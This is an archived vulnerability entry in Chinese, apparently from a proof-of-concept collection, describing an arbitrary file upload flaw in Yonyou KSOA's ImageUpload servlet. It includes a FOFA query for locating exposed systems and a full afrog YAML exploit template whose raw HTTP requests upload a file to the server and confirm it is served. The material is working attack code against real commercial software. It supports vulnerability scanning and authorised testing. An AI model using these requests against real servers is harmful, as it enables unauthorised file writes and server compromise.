---
title: 'yonyou-ufida-ksoa-image-upload-file: 用友-时空KSOA ImageUpload 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou-ufida-ksoa-image-upload-file
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-ufida-ksoa-image-upload-file.yaml
biupoc_url: https://poc.biu.life/ti/hhNZxaIuUJuiVacZRfceDmq7FFhXpJz_BCaOBt0jZ3AuPFbkeB68dtbHs_P8JgM-kcF7g8rBCFeclp72nl15YXUbLxP7zeExjj76lpDOHWk2UGV87dnxjfcm2lrUWP8P824ldj5AHJrQ4pU
references:
- https://www.cnblogs.com/pursue-security/p/17687951.html
- https://blog.csdn.net/qq_36618918/article/details/135299350
- https://www.cnblogs.com/yang-miemie/p/17714927.html
- https://blog.csdn.net/weixin_60329350/article/details/133032559
- https://github.com/gallopsec/YY-SK-KASO
- https://github.com/fliggyaa/fscanpoc
---

# yonyou-ufida-ksoa-image-upload-file: 用友-时空KSOA ImageUpload 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hhNZxaIuUJuiVacZRfceDmq7FFhXpJz_BCaOBt0jZ3AuPFbkeB68dtbHs_P8JgM-kcF7g8rBCFeclp72nl15YXUbLxP7zeExjj76lpDOHWk2UGV87dnxjfcm2lrUWP8P824ldj5AHJrQ4pU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou-ufida-ksoa-image-upload-file
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友时空KSOA是建立在SOA理念指导下研发的新一代产品,是根据流通企业前沿的IT需求推出的统一的IT基础架构,它可以让流通企业各个时期建立的IT系统之间彼此轻松对话。用友时空KSOA平台ImageUpload处存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限。fofa：app="用友-时空KSOA"

## PoC

```yaml
id: yonyou-ufida-ksoa-image-upload-file

info:
  name: 用友-时空KSOA ImageUpload 任意文件上传
  author: zan8in
  severity: high
  verified: true
  description: |
    用友时空KSOA是建立在SOA理念指导下研发的新一代产品,是根据流通企业前沿的IT需求推出的统一的IT基础架构,它可以让流通企业各个时期建立的IT系统之间彼此轻松对话。用友时空KSOA平台ImageUpload处存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限。
    fofa：app="用友-时空KSOA"
  
set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(32)
  hostname: request.url.host
rules:
  r0:
    request:
      raw: |
        POST /servlet/com.sksoft.bill.ImageUpload?filename={{randstr}}.txt&filepath=/ HTTP/1.1
        Host: {{hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.198 Safari/537.36
        Content-Length: 32
        Accept: */*
        Accept-Encoding: gzip, deflate
        Connection: close

        {{randbody}}
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /pictures/{{randstr}}.txt
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-ufida-ksoa-image-upload-file-用友-时空ksoa-imageupload-任意文件上传.yaml`](../../pocs/2025/2025_yonyou-ufida-ksoa-image-upload-file-用友-时空ksoa-imageupload-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-ufida-ksoa-image-upload-file.yaml
- https://www.cnblogs.com/pursue-security/p/17687951.html
- https://blog.csdn.net/qq_36618918/article/details/135299350
- https://www.cnblogs.com/yang-miemie/p/17714927.html
- https://blog.csdn.net/weixin_60329350/article/details/133032559
- https://github.com/gallopsec/YY-SK-KASO
- https://github.com/fliggyaa/fscanpoc
